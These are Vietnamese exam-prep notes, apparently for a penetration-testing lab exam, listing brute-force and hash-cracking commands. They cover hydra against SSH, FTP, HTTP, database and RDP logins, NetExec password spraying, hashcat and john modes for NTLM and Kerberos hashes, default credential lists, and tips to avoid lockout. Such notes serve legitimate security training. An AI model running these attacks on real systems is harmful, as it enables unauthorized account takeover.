# 07. BRUTEFORCE / HASH CRACKING (TIMEBOX 5 PHÚT)

> Đề: bruteforce dưới 5 phút (nếu thử), máy yếu dưới 10 phút.
> Ưu tiên: default creds -> credential reuse -> wordlist nhỏ -> rockyou có giới hạn.
> Luôn dùng `timeout` và `-f` để dừng khi thành công. Tránh lockout.

## 1. Chuẩn bị wordlist

```bash
# Bản giải nén sẵn trong OnThi_2026
ls -lh /home/kali/OnThi_2026/wordlists/
# /home/kali/OnThi_2026/wordlists/rockyou.txt
# /home/kali/OnThi_2026/wordlists/top10k.txt
# /home/kali/OnThi_2026/wordlists/top1k.txt

# Hoặc giải nén từ hệ thống
ls -lh /usr/share/wordlists/rockyou.txt*
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz
# Tạo list nhỏ để chạy nhanh
head -n 10000 /usr/share/wordlists/rockyou.txt > /tmp/top10k.txt
head -n 1000  /usr/share/wordlists/rockyou.txt > /tmp/top1k.txt
# Wordlist có sẵn
ls /usr/share/dirb/wordlists /usr/share/dirbuster/wordlists /usr/share/john/password.lst
```

Tạo username/password từ recon:

```bash
cewl http://<IP> -w /tmp/cewl.txt -d 2 -m 4
# kết hợp tên user, năm, mùa, công ty...
```

Default creds nhanh (thử trước khi brute):

```
admin/admin, admin/password, admin/admin123, admin/123456
root/root, root/toor, root/password
tomcat/s3cret, tomcat/tomcat
user/user, student/student, guest/guest
ftp/ftp, anonymous/anonymous
sa/sa, postgres/postgres, mysql/mysql
```

## 2. Hydra

### SSH

```bash
timeout 300 hydra -l <USER> -P /usr/share/wordlists/rockyou.txt ssh://<IP> -t 4 -f -V
timeout 300 hydra -L users.txt -p 'Password123' ssh://<IP> -t 4 -f -V
timeout 300 hydra -l <USER> -P /tmp/top1k.txt ssh://<IP> -t 4 -f -V
```

- `-t 4` với SSH để tránh bị chặn.
- `-f` dừng khi tìm thấy.
- `-e nsr` thử empty/same/reverse (có thể thêm).

### FTP

```bash
timeout 300 hydra -l <USER> -P /tmp/top10k.txt ftp://<IP> -t 4 -f -V
timeout 300 hydra -L users.txt -P pass.txt ftp://<IP> -t 4 -f -V
```

### HTTP POST login

```bash
timeout 300 hydra -l admin -P /tmp/top1k.txt \
  http://<IP>/login.php \
  -s 80 \
  http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid credentials" \
  -t 10 -f -V
```

Xem source/form để lấy đúng tên field và chuỗi báo lỗi (`F=...`).

### HTTP Basic Auth

```bash
hydra -l admin -P /tmp/top1k.txt http-get://<IP>/admin -t 10 -f -V
```

### MySQL / MSSQL

```bash
timeout 300 hydra -l root -P /tmp/top10k.txt mysql://<IP> -t 4 -f -V
timeout 300 hydra -l sa -P /tmp/top10k.txt mssql://<IP> -t 4 -f -V
```

### RDP

```bash
timeout 300 hydra -l administrator -P /tmp/top1k.txt rdp://<IP> -t 4 -f -V
```

## 3. NetExec (nxc) spray / login

```bash
# SMB local/domain
nxc smb <IP> -u <USER> -p <PASS>
nxc smb <IP> -u <USER> -p <PASS> --local-auth
nxc smb <IP> -u users.txt -p 'Password123' --continue-on-success
nxc smb <IP> -u users.txt -p pass.txt --no-bruteforce --continue-on-success

# WinRM / RDP / LDAP / FTP / SSH / MSSQL
nxc winrm <IP> -u users.txt -p 'Password123' --continue-on-success
nxc rdp <IP> -u <USER> -p <PASS>
nxc ldap <DC> -u users.txt -p 'Password123' --continue-on-success
nxc ftp <IP> -u users.txt -p pass.txt
nxc ssh <IP> -u users.txt -p pass.txt
nxc mssql <IP> -u sa -p pass.txt
```

- Kiểm tra policy trước khi spray: `nxc smb <DC> --pass-pol` / `nxc ldap <DC> -u user -p pass --pass-pol`.
- `--continue-on-success` để không dừng ở user đầu tiên.
- Với file user+pass ghép cặp: `--no-bruteforce`.

## 4. Hashcat / John

### Các mode hashcat hay dùng

| Hash | hashcat mode |
|---|---|
| NTLM | `-m 1000` |
| NetNTLMv2 | `-m 5600` |
| AS-REP (Kerberos 5 etype 23) | `-m 18200` |
| Kerberoast (RC4) | `-m 13100` |
| Kerberoast (AES) | `-m 19600` / `-m 19700` |
| JWT HS256 | `-m 16500` |
| md5crypt | `-m 500` |
| sha512crypt | `-m 1800` |
| bcrypt | `-m 3200` |
| SSH private key | `-m 22921` (mới) / `ssh2john` |

### Lệnh mẫu

```bash
hashcat -m 1000 ntlm.txt /usr/share/wordlists/rockyou.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
hashcat -m 5600 netntlmv2.txt /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --format=NT hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
john --show hashes.txt
```

### File hash (zip, keepass, pdf, ssh)

```bash
zip2john file.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
keepass2john db.kdbx > kp.hash
john --wordlist=/usr/share/wordlists/rockyou.txt kp.hash
pdf2john file.pdf > pdf.hash
john --wordlist=/usr/share/wordlists/rockyou.txt pdf.hash
ssh2john id_rsa > ssh.hash
john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
```

### Online cracking (được tra Internet)

- https://crackstation.net/
- https://hashes.com/en/decrypt/hash
- https://www.md5decrypt.org/

## 5. Timebox và tránh lockout

- Luôn bọc `timeout 300 ...`.
- Với SSH: `-t 4`; với HTTP: `-t 10`; RDP: `-t 2-4`.
- Kiểm tra `pass-pol` trước khi spray; nếu lockout threshold thấp -> chỉ thử 1-2 password phổ biến.
- Nếu đã có credential ở máy khác: thử lại trước khi brute.
- Nếu brute quá 5 phút không ra: dừng, chuyển hướng khác (CVE, config, share).
- Ghi lại username/password tìm được vào notes ngay.

## 6. Kiểm tra nhanh default creds (script)

```bash
cat > /tmp/creds.txt <<'EOF'
admin:admin
admin:password
admin:admin123
admin:123456
root:root
root:toor
tomcat:s3cret
student:student
guest:guest
ftp:ftp
EOF
hydra -C /tmp/creds.txt ssh://<IP> -t 4 -f -V
hydra -C /tmp/creds.txt ftp://<IP> -t 4 -f -V
nxc smb <IP> -u <USER> -p <PASS> --local-auth
```

## 7. Lưu ý

- `rockyou.txt` có thể chưa giải nén; kiểm tra `ls`.
- Với hash NTLM từ `secretsdump`, dùng `-m 1000`.
- Với NetNTLMv2 bắt được qua responder/ntlmrelayx, dùng `-m 5600`.
- Khi crack xong: thử ngay credential đó trên các dịch vụ (SSH, SMB, WinRM, RDP, web admin, AD).
